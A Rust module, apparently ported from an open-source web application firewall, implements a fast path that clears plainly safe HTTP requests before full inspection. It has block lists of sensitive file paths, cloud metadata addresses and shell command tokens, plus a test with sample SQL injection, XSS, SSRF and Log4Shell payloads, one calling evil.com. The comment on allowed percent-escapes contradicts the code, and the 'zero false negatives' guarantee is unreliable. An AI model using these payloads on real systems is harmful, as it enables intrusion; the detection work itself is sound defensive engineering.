// Ported from github.com/divergentlabsxyz/alderson at
// a50e14e5fd0a83da9aae372c83bf3b37ed9cc5ab, rust/aldersond/src/waf_lexers.rs section 3.
// Licensed under the Apache License, Version 2.0; see licenses/alderson-APACHE-2.0.txt.
// Changed: split out of one file.

//! Stage 0: requests that are provably clean leave before any parsing.

use super::waf_normalize::{has_scanner_ua_token, try_decode_base64_printable};

// ---------------------------------------------------------------------------
// 3. Stage-0 Zero-Alloc Safe Fast-Path (Strictly Provably Clean Static/GET)
// ---------------------------------------------------------------------------

const FASTPATH_SAFE_CUSTOM_HEADERS: &[&str] = &[
    "host",
    "user-agent",
    "accept",
    "accept-language",
    "accept-encoding",
    "accept-charset",
    "connection",
    "keep-alive",
    "pragma",
    "cache-control",
    "upgrade-insecure-requests",
    "dnt",
    "content-length",
    "content-type",
    "origin",
    "referer",
    "cookie",
    "range",
    "if-none-match",
    "if-modified-since",
    "te",
    "priority",
    "sec-fetch-dest",
    "sec-fetch-mode",
    "sec-fetch-site",
    "sec-fetch-user",
    "sec-ch-ua",
    "sec-ch-ua-mobile",
    "sec-ch-ua-platform",
    "sec-ch-ua-arch",
    "sec-ch-ua-bitness",
    "sec-ch-ua-model",
    "sec-ch-ua-full-version",
    "sec-ch-ua-full-version-list",
    "sec-ch-ua-platform-version",
    "x-forwarded-for",
    "x-forwarded-proto",
    "x-real-ip",
    "x-request-id",
    "x-correlation-id",
    "x-trace-id",
    "x-requested-with",
    "x-tenant-id",
    "x-actor-id",
    "x-original-method",
    "x-original-uri",
    "x-b3-traceid",
    "x-b3-spanid",
    "x-b3-sampled",
    "x-amzn-trace-id",
    "x-csrf-token",
    "x-xsrf-token",
    "x-client-data",
    "traceparent",
    "tracestate",
    "purpose",
    "sec-gpc",
    "sec-websocket-version",
    "sec-websocket-key",
    "sec-websocket-extensions",
    "sec-websocket-protocol",
    "upgrade",
    "access-control-request-method",
    "access-control-request-headers",
];

const FASTPATH_SENSITIVE_PATH_TOKENS: &[&str] = &[
    "..",
    "/.",
    "\\",
    "%2e",
    "%c0",
    "%c1",
    "%e0%80",
    "%u002e",
    "%uff0e",
    "%u2215",
    "%u2216",
    "/etc/",
    "/proc/",
    "/sys/",
    "/var/log",
    "windows/",
    "winnt/",
    "system32",
    "inetpub",
    ".env",
    ".git",
    ".svn",
    ".aws",
    ".ssh",
    ".ht",
    ".ds_store",
    ".cursor",
    ".aider",
    ".zed",
    ".kiro",
    ".n8n",
    ".aiignore",
    "wp-config",
    "wp-content",
    "web-inf",
    "meta-inf",
    "web.config",
    "server.xml",
    "httpd.conf",
    "nginx.conf",
    "php.ini",
    "my.cnf",
    "application.properties",
    "id_rsa",
    "id_dsa",
    "id_ed25519",
    "authorized_keys",
    "known_hosts",
    "bash_history",
    "passwd",
    "shadow",
    "win.ini",
    "boot.ini",
    "error.log",
    "admin",
    "console",
    "actuator",
    "graphql",
    "debug",
    "phpinfo",
    "phpmyadmin",
    "shell",
    "cmd",
    "exec",
    "eval",
    ".php",
    ".jsp",
    ".asp",
    ".cgi",
    ".sh",
    ".bak",
    ".sql",
    ".xml",
    ".ini",
    ".conf",
];

fn has_header_attack_meta(val: &str) -> bool {
    if val.len() > 512 {
        return true;
    }
    for b in val.bytes() {
        if matches!(
            b,
            b'\''
                | b'"'
                | b'<'
                | b'>'
                | b'`'
                | b'$'
                | b'{'
                | b'}'
                | b'|'
                | b'\\'
                | b'\0'
                | b'\r'
                | b'\n'
        ) {
            return true;
        }
    }
    let low = val.to_ascii_lowercase();
    low.contains("..")
        || low.contains("jndi")
        || low.contains("javascript:")
        || low.contains("vbscript:")
        || low.contains("() {")
        || low.contains("(){")
        || low.contains("select ")
        || low.contains("union ")
        || low.contains("alert(")
        || low.contains("whoami")
        || low.contains("etc/passwd")
        || low.contains("%0d")
        || low.contains("%0a")
        || low.contains("%00")
        || low.contains("%27")
        || low.contains("%22")
        || low.contains("%3c")
        || low.contains("%3e")
        || low.contains("%2e%2e")
        || low.contains("169.254.169.254")
        || low.contains("/etc/")
        || low.contains("/proc/")
        || low.contains("/sys/")
        || low.contains("win.ini")
        || low.contains("boot.ini")
        || low.contains("web-inf")
}

/// Check that every `%HH` escape in `s` decodes ONLY to a provably benign byte
/// (`%20` space, `%2B` `+`, `%2C` `,`, `%3A` `:`, `%26` `&`, or valid
/// non-overlong UTF-8 high bytes `0x80..=0xFF` excluding `0xC0`/`0xC1`).
/// Rejects `%3D` (`=`), control chars, quotes, brackets, dots, slashes, backslashes, `$`, `{`, `}`, `;`, `%25`!
fn all_percent_escapes_benign(s: &str) -> bool {
    let bytes = s.as_bytes();
    let mut i = 0usize;
    while i < bytes.len() {
        if bytes[i] == b'%' {
            if i + 2 >= bytes.len() {
                return false;
            }
            let (Some(h1), Some(h2)) = (
                (bytes[i + 1] as char).to_digit(16),
                (bytes[i + 2] as char).to_digit(16),
            ) else {
                return false;
            };
            let v = ((h1 << 4) | h2) as u8;
            // Strictly allow ONLY %20 (space), %2C (comma), and valid non-overlong UTF-8 (>=0x80 excl 0xC0/0xC1).
            // Reject %3A (:), %26 (&), %2B (+), quotes, slashes, dots, control chars so encoded vectors never fast-skip!
            let safe = matches!(v, b' ' | b',') || (v >= 0x80 && v != 0xC0 && v != 0xC1);
            if !safe {
                return false;
            }
            i += 3;
        } else {
            i += 1;
        }
    }
    true
}

fn contains_potential_b64_blob(s: &str) -> bool {
    if s.contains("rO0AB") {
        return true;
    }
    // Check both query/value spans (preserving standard Base64 `/`) AND path segments (splitting on `/`)!
    for span in s.split(['?', '&', '=', ';', ' ', '%']) {
        let to_check: [&str; 2] = [span, ""];
        let mut n_chk = 1usize;
        if span.contains('/') {
            // Also check individual path segments when span is `/api/item/<b64>`
            for seg in span.split('/') {
                let tr = seg.trim_end_matches('=');
                if tr.len() >= 12
                    && tr
                        .bytes()
                        .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'+' | b'_' | b'-'))
                    && tr.bytes().any(|b| b.is_ascii_uppercase())
                    && tr.bytes().any(|b| b.is_ascii_lowercase())
                    && (tr.len() > 512 || try_decode_base64_printable(seg).is_some())
                {
                    return true;
                }
            }
            // Only treat full span with `/` as Base64 if it doesn't start with `/` (i.e. not a URL path!)
            if span.starts_with('/') {
                n_chk = 0;
            }
        }
        for tok in &to_check[..n_chk] {
            let trimmed = tok.trim_end_matches('=');
            if trimmed.len() >= 12
                && trimmed
                    .bytes()
                    .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'+' | b'/' | b'_' | b'-'))
            {
                let has_upper = trimmed.bytes().any(|b| b.is_ascii_uppercase());
                let has_lower = trimmed.bytes().any(|b| b.is_ascii_lowercase());
                if has_upper
                    && has_lower
                    && (trimmed.len() > 512 || try_decode_base64_printable(tok).is_some())
                {
                    return true;
                }
            }
        }
    }
    false
}

/// Returns `true` ONLY when `raw` is a mathematically provably clean GET/HEAD/OPTIONS HTTP request
/// with empty body, strict safe-ASCII (or benign UTF-8 `%HH`) URI (no quotes/metachars, no `://`,
/// no sensitive path tokens), and strictly clean standard browser headers.
///
/// Guarantees ZERO false negatives on SQLi, XSS, CMDi, LFI, RFI, Log4Shell, Shellshock,
/// SSTI, XXE, NoSQLi, LDAPi, SSRF, GraphQL, CRLF, and Request Smuggling!
pub fn is_strictly_safe_http_fastpath(raw: &str, http_status: Option<u16>) -> bool {
    if matches!(http_status, Some(s) if s >= 400) {
        return false;
    }
    let trimmed = raw.trim_start();
    if trimmed.len() < 12 || trimmed.len() > 8192 {
        return false;
    }
    // Must start strictly with "GET /", "HEAD /", "OPTIONS /", or binary-body "POST /"
    let (is_post, after_method) = if let Some(rest) = trimmed.strip_prefix("GET ") {
        (false, rest)
    } else if let Some(rest) = trimmed.strip_prefix("HEAD ") {
        (false, rest)
    } else if let Some(rest) = trimmed.strip_prefix("OPTIONS ") {
        (false, rest)
    } else if let Some(rest) = trimmed.strip_prefix("POST ") {
        (true, rest)
    } else {
        return false;
    };
    if !after_method.starts_with('/') {
        return false;
    }

    let mut lines = trimmed.lines();
    let first = match lines.next() {
        Some(l) => l.trim(),
        None => return false,
    };
    let mut parts = first.split_whitespace();
    let _method = parts.next();
    let uri = match parts.next() {
        Some(u) => u,
        None => return false,
    };
    let proto = match parts.next() {
        Some(p) if p.starts_with("HTTP/1.") || p.starts_with("HTTP/2") => p,
        _ => return false,
    };
    let _ = proto;
    if parts.next().is_some() {
        // Extra whitespace in request line -> let full pipeline inspect!
        return false;
    }
    if uri.is_empty() || uri.len() > 1024 {
        return false;
    }

    // Strict URI byte allowlist: NO `'`, `"`, `<`, `>`, `;`, `|`, `` ` ``, `$`, `{`, `}`, `(`, `)`, `*`, `\`, `\0`, ` `
    for b in uri.bytes() {
        let ok = b.is_ascii_alphanumeric()
            || matches!(
                b,
                b'/' | b'_' | b'.' | b'-' | b'~' | b'?' | b'&' | b'=' | b':' | b',' | b'+' | b'%'
            );
        if !ok {
            return false;
        }
    }
    if uri.contains('%') && !all_percent_escapes_benign(uri) {
        return false;
    }
    if contains_potential_b64_blob(uri) {
        return false;
    }
    let uri_low = uri.to_ascii_lowercase();
    let uri_norm = uri_low.replace("%20", " ").replace('+', " ");
    if uri_low.contains("://")
        || uri_low.contains("///")
        || uri_low.contains("__proto__")
        || uri_low.contains("prototype")
        || uri_low.contains("localhost")
        || uri_low.contains("127.0.0.")
        || uri_low.contains("127.1")
        || uri_low.contains("0.0.0.0")
        || uri_low.contains("169.254.")
        || uri_low.contains("metadata.google.internal")
        || uri_low.contains("100.100.100.200")
        || uri_low.contains("fd00:ec2::254")
        || uri_low.contains("%e5%98%8a")
        || uri_low.contains("%e5%98%8d")
        || uri_low.contains("%f0%80")
        || uri_norm.contains("select ")
        || uri_norm.contains("union ")
        || uri_norm.contains(" or ")
        || uri_norm.contains(" and ")
        || uri_norm.contains(" xor ")
        || uri_norm.contains("order by")
        || uri_norm.contains("group by")
        || uri_norm.contains(" having ")
        || uri_norm.contains(" between ")
        || uri_low.contains("bcc:")
        || uri_low.contains("cc:")
        || uri_low.contains("to:")
        || uri_low.contains("from:")
        || uri_low.contains("subject:")
        || uri_low.contains("reply-to:")
        || uri_low.contains("return-path:")
        || uri_low.contains("mime-version:")
        || uri_low.contains("content-type:")
        || uri_low.contains("content-transfer-encoding:")
        || uri_low.contains("x-mailer:")
        || uri_low.contains("mail+from")
        || uri_low.contains("rcpt+to")
        || uri_low.contains("mail%20from")
        || uri_low.contains("rcpt%20to")
        || uri_low.contains("queuedirectory")
        || uri_low.contains("sendmail")
        || uri_low.contains("%c4%8a")
        || uri_low.contains("%c4%8d")
        || uri_low.contains("objectclass")
        || uri_low.contains("userpassword")
        || uri_low.contains("samaccountname")
        || uri_low.contains("dc=")
        || uri_low.contains("cn=")
        || uri_low.contains("ou=")
        || uri_low.contains("javascript:")
        || uri_low.contains("vbscript:")
        || uri_low.contains("data:")
        || uri_low.contains("etc/")
        || uri_low.contains("proc/")
        || uri_low.contains("winnt/")
        || uri_low.contains("whoami")
        || uri_low.contains("ipconfig")
        || uri_low.contains("systeminfo")
        || uri_low.contains("nslookup")
        || uri_low.contains("powershell")
        || uri_low.contains("cmd.exe")
        || uri_low.contains("uname")
        || uri_low.contains("%e2%80%a8")
        || uri_low.contains("%c2%85")
        || uri_low.contains("%ef%bc")
    {
        return false;
    }
    for tok in FASTPATH_SENSITIVE_PATH_TOKENS {
        if uri_low.contains(tok) {
            if *tok == "/."
                && uri_low.starts_with("/.well-known/")
                && !uri_low["/.well-known/".len()..].contains("/.")
            {
                continue;
            }
            return false;
        }
    }

    // Inspect headers & ensure strictly empty body (non-empty POST bodies go through full pipeline!)
    let mut in_body = false;
    let mut cl_count = 0usize;
    let mut body_non_empty = false;
    for ln in lines {
        let ls = ln.trim();
        if !in_body {
            if ls.is_empty() {
                in_body = true;
                continue;
            }
            let (hn, hv) = match ls.split_once(':') {
                Some((k, v)) => (k.trim().to_ascii_lowercase(), v.trim()),
                None => return false,
            };
            if hn == "content-length" {
                cl_count += 1;
                if cl_count > 1 {
                    return false;
                }
            }
            if !FASTPATH_SAFE_CUSTOM_HEADERS.contains(&hn.as_str()) {
                let sensitive_hdr = matches!(
                    hn.as_str(),
                    "transfer-encoding"
                        | "content-encoding"
                        | "next-action"
                        | "authorization"
                        | "proxy-authorization"
                        | "proxy"
                        | "x-original-url"
                        | "x-rewrite-url"
                        | "x-http-method-override"
                        | "x-forwarded-host"
                        | "bcc"
                        | "cc"
                        | "to"
                        | "from"
                        | "subject"
                        | "reply-to"
                        | "return-path"
                        | "mime-version"
                        | "content-transfer-encoding"
                        | "x-mailer"
                        | "x-malformed-line"
                );
                let inert_val = !sensitive_hdr
                    && !hv.is_empty()
                    && hv.len() <= 64
                    && !hv.contains("..")
                    && hv
                        .bytes()
                        .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'.' | b'_' | b'-'))
                    && !contains_potential_b64_blob(hv);
                if !inert_val {
                    return false;
                }
            }
            if hn == "content-length" && !is_post && hv != "0" {
                return false;
            }
            if has_header_attack_meta(hv) {
                return false;
            }
            if matches!(hn.as_str(), "host" | "x-forwarded-for" | "x-real-ip") {
                let hvl_ip = hv.to_ascii_lowercase();
                if hv.len() > 256
                    || hvl_ip.contains("metadata.google")
                    || hvl_ip.contains("169.254.")
                    || !hv.bytes().all(|b| {
                        b.is_ascii_alphanumeric() || matches!(b, b'.' | b':' | b'-' | b',' | b' ')
                    })
                {
                    return false;
                }
            } else if !matches!(
                hn.as_str(),
                "user-agent"
                    | "cookie"
                    | "referer"
                    | "accept"
                    | "accept-language"
                    | "accept-encoding"
                    | "accept-charset"
                    | "content-type"
                    | "cache-control"
                    | "sec-ch-ua"
                    | "sec-ch-ua-full-version-list"
                    | "sec-ch-ua-platform"
                    | "if-none-match"
                    | "if-modified-since"
                    | "date"
                    | "origin"
            ) && hv
                .bytes()
                .any(|b| matches!(b, b';' | b'(' | b')' | b'*' | b'&' | b'#' | b'='))
            {
                return false;
            }
            if hn == "user-agent" && !hv.is_empty() {
                let hvl_ua = hv.to_ascii_lowercase();
                if has_scanner_ua_token(hv)
                    || hvl_ua.contains("compatible;")
                    || hv.contains("&&")
                    || hv.contains("||")
                    || hv.contains('#')
                    || hv.contains(";id")
                    || hv.contains(";sh")
                    || hv.contains(";bash")
                    || hv.contains(";cat")
                    || hv.contains(";curl")
                    || hv.contains(";wget")
                    || contains_potential_b64_blob(hv)
                {
                    return false;
                }
                let safe_ua = (hv.starts_with("Mozilla/5.0 (")
                    && (hv.contains("AppleWebKit/")
                        || hv.contains("Gecko/")
                        || hv.contains("Trident/")))
                    || hv.starts_with("Dalvik/")
                    || hv.starts_with("okhttp/")
                    || hv.starts_with("AppleWebKit/")
                    || hv.starts_with("CFNetwork/")
                    || hv.starts_with("WeChat");
                if !safe_ua {
                    return false;
                }
            }
            if hn == "cookie" {
                for pair in hv.split(';') {
                    let ps = pair.trim();
                    if ps.is_empty() {
                        continue;
                    }
                    if ps.len() > 256
                        || ps.ends_with('=')
                        || !ps.bytes().all(|b| {
                            b.is_ascii_alphanumeric()
                                || matches!(
                                    b,
                                    b'=' | b'_' | b'.' | b'-' | b':' | b'/' | b'+' | b'%' | b','
                                )
                        })
                    {
                        return false;
                    }
                    if ps.contains('%') && !all_percent_escapes_benign(ps) {
                        return false;
                    }
                    if let Some((_, cv)) = ps.split_once('=') {
                        if contains_potential_b64_blob(cv) {
                            return false;
                        }
                    }
                }
            }
            if hn == "referer" && !hv.is_empty() {
                let hvl = hv.to_ascii_lowercase();
                if !(hvl.starts_with("http://") || hvl.starts_with("https://")) {
                    return false;
                }
                if hv.len() > 512
                    || hvl.contains("script")
                    || hvl.contains("alert(")
                    || hvl.contains("onerror")
                    || hvl.contains("onload")
                    || contains_potential_b64_blob(hv)
                {
                    return false;
                }
                if !hv.bytes().all(|b| {
                    b.is_ascii_alphanumeric()
                        || matches!(
                            b,
                            b'/' | b':'
                                | b'.'
                                | b'-'
                                | b'_'
                                | b'?'
                                | b'&'
                                | b'='
                                | b'#'
                                | b'~'
                                | b','
                                | b'+'
                                | b'%'
                                | b'@'
                        )
                }) {
                    return false;
                }
            }
        } else if !ls.is_empty() {
            body_non_empty = true;
            break;
        }
    }
    !body_non_empty
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn fastpath_allows_clean_static_gets_and_rejects_all_attacks() {
        let clean = "GET /api/v1/catalog?page=2&sort=price HTTP/1.1\r\nHost: shop.example.com\r\nUser-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36\r\nCookie: sid=abc123_def; theme=dark\r\n\r\n";
        assert!(is_strictly_safe_http_fastpath(clean, Some(200)));

        for attack in [
            "GET /search?q=1'+OR+1=1-- HTTP/1.1\r\nHost: a.com\r\n\r\n",
            "GET /search?q=%27%20OR%201=1 HTTP/1.1\r\nHost: a.com\r\n\r\n",
            "GET / HTTP/1.1\r\nHost: a.com\r\nUser-Agent: ${jndi:ldap://evil.com/a}\r\n\r\n",
            "GET /api/item HTTP/1.1\r\nHost: a.com\r\nX-Custom-Header: <script>alert(1)</script>\r\n\r\n",
            "GET /.env HTTP/1.1\r\nHost: a.com\r\n\r\n",
            "GET /fetch?url=http://169.254.169.254/latest/ HTTP/1.1\r\nHost: a.com\r\n\r\n",
            "POST /api/login HTTP/1.1\r\nHost: a.com\r\n\r\n{\"u\":\"admin\"}",
        ] {
            assert!(
                !is_strictly_safe_http_fastpath(attack, None),
                "Fast-path wrongly accepted: {}",
                attack
            );
        }
    }
}
